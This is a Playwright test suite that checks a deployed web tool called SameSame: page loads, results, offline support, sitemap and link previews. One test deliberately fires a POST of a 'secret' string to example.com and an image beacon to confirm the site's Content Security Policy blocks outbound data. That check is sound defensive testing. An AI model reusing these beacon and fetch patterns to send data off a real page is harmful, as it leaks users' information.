/**
 * Checks a deployed site end to end. Run with LIVE_URL set to its address:
 *   LIVE_URL=https://sunilsk17.github.io/SameSame/ npm run test:live
 * CI runs it after every deploy to GitHub Pages.
 */
import { expect, test, type Page } from "@playwright/test";
import { PRESET_ORDER } from "../../src/lib/engine/presets";
import { TASKS } from "../../src/lib/tasks";
import { expectedSummary } from "../helpers";

const BASE = (process.env.LIVE_URL ?? "").replace(/\/?$/, "/");
const at = (path = "") => new URL(path, BASE).toString();
const BUCKETS = ["matched", "matched_diff", "grouped", "review", "only_a", "only_b"] as const;

test.skip(!process.env.LIVE_URL, "Set LIVE_URL to the deployed site, e.g. https://user.github.io/SameSame/");

function trackErrors(page: Page) {
  const errors: string[] = [];
  page.on("pageerror", (e) => errors.push(e.message));
  page.on("console", (m) => m.type() === "error" && errors.push(m.text()));
  return errors;
}

test("every page loads without errors", async ({ page }) => {
  for (const path of ["", "app/", "privacy/", ...TASKS.map((t) => `${t.slug}/`)]) {
    const errors = trackErrors(page);
    const res = await page.goto(at(path));
    expect(res?.status(), path || "/").toBe(200);
    await expect(page.getByRole("heading", { level: 1 })).toBeVisible();
    await page.waitForLoadState("networkidle");
    expect(errors, path || "/").toEqual([]);
    page.removeAllListeners("console");
    page.removeAllListeners("pageerror");
  }
});

for (const preset of PRESET_ORDER) {
  test(`sample matches the engine: ${preset}`, async ({ page }) => {
    const expected = await expectedSummary(preset);
    await page.goto(at(`app/?preset=${preset}&sample=1`));
    await page.getByTestId("run").click();
    await expect(page.getByTestId("tile-matched")).toBeVisible();
    for (const k of BUCKETS) await expect(page.getByTestId(`count-${k}`), k).toHaveText(expected[k].toLocaleString("en-US"));
  });
}

test("the browser refuses connections to other sites", async ({ page }) => {
  await page.goto(at("app/"));
  await expect(page.locator('meta[http-equiv="Content-Security-Policy"]')).toHaveAttribute("content", /connect-src 'self'/);
  const blocked = await page.evaluate(
    () =>
      new Promise<string[]>((resolve) => {
        const seen: string[] = [];
        document.addEventListener("securitypolicyviolation", (e) => seen.push(e.effectiveDirective));
        fetch("https://example.com/upload", { method: "POST", body: "secret" }).catch(() => undefined);
        new Image().src = "https://example.com/pixel.png?secret";
        setTimeout(() => resolve([...new Set(seen)].sort()), 1500);
      }),
  );
  expect(blocked).toEqual(["connect-src", "img-src"]);
});

test("installable, and works offline after the first visit", async ({ page, context }) => {
  await page.goto(at("app/"));
  const manifest = await page.evaluate(async (href) => (await fetch(href)).json(), at("manifest.webmanifest"));
  expect(manifest.start_url).toBe(new URL("app/", BASE).pathname);
  for (const icon of manifest.icons as { src: string }[]) {
    expect((await page.request.get(new URL(icon.src, BASE).toString())).status(), icon.src).toBe(200);
  }
  await page.evaluate(() => navigator.serviceWorker.ready);
  await page.reload();
  await expect.poll(() => page.evaluate(() => navigator.serviceWorker.controller?.scriptURL ?? "")).toBe(at("sw.js"));
  await context.setOffline(true);
  await page.goto(at("app/?preset=bank-reconciliation&sample=1"));
  await page.getByTestId("run").click();
  await expect(page.getByTestId("results-grid")).toBeVisible();
});

test("sitemap and robots point at the site", async ({ request }) => {
  const sitemap = await (await request.get(at("sitemap.xml"))).text();
  expect(sitemap).toContain(`<loc>${at("app/")}</loc>`);
  expect(sitemap).toContain(`<loc>${at(`${TASKS[0].slug}/`)}</loc>`);
  expect(await (await request.get(at("robots.txt"))).text()).toContain(`Sitemap: ${at("sitemap.xml")}`);
});

test("link previews have an image that loads", async ({ page, request }) => {
  await page.goto(BASE);
  const image = await page.locator('meta[property="og:image"]').getAttribute("content");
  expect(image).toBe(at("og-image.png"));
  const res = await request.get(image!);
  expect(res.status()).toBe(200);
  expect(res.headers()["content-type"]).toBe("image/png");
  await expect(page.locator('meta[name="twitter:card"]')).toHaveAttribute("content", "summary_large_image");
});

test("unknown addresses get the site's own 404 page", async ({ page }) => {
  const res = await page.goto(at("no-such-page/"));
  expect(res?.status()).toBe(404);
  await expect(page.getByRole("link", { name: "Open the tool" }).first()).toBeVisible();
});
